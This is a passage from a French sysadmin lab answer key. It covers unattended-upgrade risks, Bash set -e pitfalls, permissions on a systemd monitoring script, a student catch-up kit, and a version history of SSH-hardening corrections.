- **Risques** : redémarrage de services en pleine journée, régression introduite par un correctif, noyau mis à jour mais non actif tant qu'on ne redémarre pas (`/var/run/reboot-required`). Redémarrage automatique désactivé par défaut (`Automatic-Reboot "false"`) : en production, on redémarre dans une fenêtre de maintenance, idéalement après validation sur un environnement de test. Seules les origines `-security` sont actives par défaut dans `50unattended-upgrades`.

## Pièges fréquents

- `((alertes++))` quand `alertes` vaut 0 : l'expression vaut 0, donc code retour 1, et `set -e` **arrête le script**. Utiliser `alertes=$((alertes + 1))`.
- `grep -c` sans `|| true` : aucun résultat = code retour 1 = script arrêté par `set -e` / `pipefail`.
- `controle` absent de `systemd-journal` : la section SSH reste vide (journal illisible) sans erreur visible.
- Script modifiable par `controle` (propriétaire ou droits trop larges) : le compte de service pourrait réécrire ce qu'il exécute.
- `20auto-upgrades` absent : `sudo dpkg-reconfigure -plow unattended-upgrades`.

## Kit de rattrapage

Les deux unités `controle.service` / `controle.timer` ci-dessus et le squelette du script avec **une seule** fonction complétée (`verifier_disques`) : l'étudiant écrit les trois autres.

# Historique des versions

| Version | Date | Modifications |
|--------|----------|--------------------------------------------------------------|
| 1.0 | 30/11/2026 | Première version. |
| 1.1 | 30/11/2026 | Corrigé 1.3 : script de sauvegarde en `0700` (au lieu de `0755`), `umask 077` et archive existante en `0600`. 2.1 : question « contre quelle attaque la clé protège-t-elle, et contre quoi pas ? » (posée à l'oral aux étudiants de la v1.0). 2.2 : question sur le préfixe `10-` reformulée (aucun autre fichier n'est livré dans `sshd_config.d/`). Annexe : indice « 1.4 · Créer les comptes » (mot de passe d'`alice`, `usermod -aG`). Historique retiré du sujet (corrigé seulement). Corrigé phase 2 : explications sur `KbdInteractiveAuthentication` et sur `ProxyJump` (relais, pas rebond, mise en place pas à pas, une paire de clés par personne et par poste), durcissement du bastion. |
